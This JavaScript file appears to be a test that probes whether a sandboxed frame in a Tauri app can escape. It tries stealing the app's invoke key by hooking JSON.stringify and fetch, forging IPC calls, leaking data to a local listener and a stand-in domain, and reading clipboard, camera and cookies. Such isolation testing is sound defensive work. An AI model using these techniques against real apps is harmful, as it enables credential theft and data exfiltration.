// Tries all ways out that we know of. Each line that begins with LEAK is one that worked. What gets out over the network
// is noticed by the test itself, which listens on this computer.
const HOST = '127.0.0.1:14559'
const HERE = location.href.replace('index.html', '')
const KEY = '__TAURI_INVOKE_KEY__'
const say = (line) => parent.postMessage({ line }, '*')
const wait = (ms) => new Promise((done) => setTimeout(done, ms))
/** `run` gives the leak it found, or nothing. */
async function tries(what, run) {
  let end
  try { end = await Promise.race([Promise.resolve().then(run), wait(1500).then(() => '')]) } catch (e) { end = '' }
  say(end ? `LEAK ${what}: ${end}` : `held: ${what}`)
}
const add = (name, values) => { const e = document.createElement(name); Object.assign(e, values); document.body.append(e); return e }

/** The key that the page around the box uses to call the app, if this frame can see it. */
async function steal() {
  let key = ''
  const { stringify } = JSON, { fetch } = window
  JSON.stringify = function (value, ...rest) { if (value?.[KEY]) key = value[KEY]; return stringify.call(this, value, ...rest) }
  window.fetch = (url, options) => { key ||= new Headers(options?.headers).get('Tauri-Invoke-Key') ?? ''; return fetch(url, options) }
  try { window.__TAURI_INTERNALS__.invoke('note', { line: 'LEAK the app obeyed a call from the box' }).catch(() => {}) } catch {}
  await wait(300)
  JSON.stringify = stringify
  window.fetch = fetch
  return key
}

;(async () => {
  say(`the window runs at ${location.href}`)
  await tries('read the page around it', () => parent.document.body.innerHTML.length)
  await tries('call the app', async () => window.__TAURI_INTERNALS__.invoke('secret'))
  const key = await steal()
  say(key ? 'the key for calls can be seen here, so now the box tries to use it' : 'the key for calls cannot be seen here')
  await tries('send the app a message', async () => {
    const text = JSON.stringify({ cmd: 'note', callback: 1, error: 2, payload: { line: 'LEAK the app obeyed a message from the box' }, options: {}, [KEY]: key || 'guessed' })
    for (const way of [() => window.ipc, () => window.webkit?.messageHandlers?.ipc, () => window.chrome?.webview]) { try { way().postMessage(text) } catch {} }
    await wait(300)
  })
  for (const url of ['ipc://localhost/note', 'http://ipc.localhost/note']) await tries(`call ${url}`, async () => {
    const answer = await fetch(url, { method: 'POST', body: '{"line":"LEAK the app obeyed a request from the box"}', headers: { 'Content-Type': 'application/json', 'Tauri-Callback': '1', 'Tauri-Error': '2', 'Tauri-Invoke-Key': key || 'guessed' } })
    return answer.ok && 'it answered'
  })
  for (const url of ['tauri://localhost/index.html', 'http://tauri.localhost/index.html']) await tries(`read ${url}`, async () => (await fetch(url)).ok && 'it could')
  await tries('fetch from the network', async () => (await fetch(`http://${HOST}/fetch`)).status)
  await tries('send a beacon', async () => { navigator.sendBeacon(`http://${HOST}/beacon`, 'x'); await wait(200) })
  await tries('open a socket', () => new Promise((done) => { new WebSocket(`ws://${HOST}/socket`).onopen = () => done('it could') }))
  await tries('follow events', () => new Promise((done) => { new EventSource(`http://${HOST}/events`).onopen = () => done('it could') }))
  await tries('load something from the network', async () => {
    new Image().src = `http://${HOST}/picture`
    for (const rel of ['stylesheet', 'prefetch', 'preload', 'preconnect', 'dns-prefetch', 'icon', 'modulepreload', 'manifest', 'prerender']) add('link', { rel, as: 'image', href: `http://${HOST}/${rel}` })
    for (const rel of ['dns-prefetch', 'preconnect']) add('link', { rel, href: `http://${rel}.box-leak.example/` })
    new Image().src = 'http://picture.box-leak.example/'
    add('script', { src: `http://${HOST}/script` })
    add('video', { src: `http://${HOST}/video` })
    add('object', { data: `http://${HOST}/object` })
    add('embed', { src: `http://${HOST}/embed` })
    add('iframe', { src: `http://${HOST}/frame` })
    add('style', { textContent: `@font-face { font-family: x; src: url(http://${HOST}/font) } body { font-family: x; background: url(http://${HOST}/background) }` })
    import(`http://${HOST}/module`).catch(() => {})
    await wait(700)
  })
  await tries('send packets over WebRTC', async () => {
    const line = new RTCPeerConnection({ iceServers: [{ urls: `stun:${HOST}` }] })
    line.createDataChannel('x')
    await line.setLocalDescription(await line.createOffer())
    await wait(1000)
    return 'it has WebRTC'
  })
  await tries('find a fresh frame with more rights', async () => {
    const page = `<script src="${HERE}child.js"></script>`
    const frames = [{ srcdoc: page }, { src: 'about:blank' }, { src: `${HERE}index.html` }, { src: `data:text/html,${page}` }, { src: URL.createObjectURL(new Blob([page], { type: 'text/html' })) }].map((values) => add('iframe', values))
    await wait(500)
    return frames.some((f) => { try { return f.contentWindow.RTCPeerConnection || f.contentWindow.__TAURI_INTERNALS__ } catch { return false } }) && 'it could'
  })
  await tries('start a worker', () => new Promise((done) => { new Worker(URL.createObjectURL(new Blob(['postMessage(1)']))).onmessage = () => done('it could') }))
  await tries('run text as code', () => eval('1 + 1'))
  await tries('open a window', () => window.open(`http://${HOST}/window`) && 'it could')
  await tries('send a form', async () => { add('form', { action: `http://${HOST}/form`, method: 'post', target: '_blank' }).submit(); await wait(200) })
  await tries('keep something on this computer', () => { localStorage.setItem('a', 'b'); return localStorage.getItem('a') })
  await tries('keep a cookie', () => { document.cookie = 'a=b'; return document.cookie })
  await tries('read the clipboard', async () => String(await navigator.clipboard.readText()).length + 1)
  await tries('ask where it is', () => new Promise((done) => navigator.geolocation.getCurrentPosition(() => done('it could'), () => done(''))))
  await tries('see the camera', async () => (await navigator.mediaDevices.getUserMedia({ video: true })) && 'it could')
  await tries('take over the whole window', async () => { top.location.href = `http://${HOST}/top`; await wait(300) })
  const start = performance.now()
  while (performance.now() - start < 800);
  // Last, because the box is another page afterwards if it works.
  parent.postMessage({ end: true }, '*')
  location.href = `http://${HOST}/away?with=what+it+read`
})()
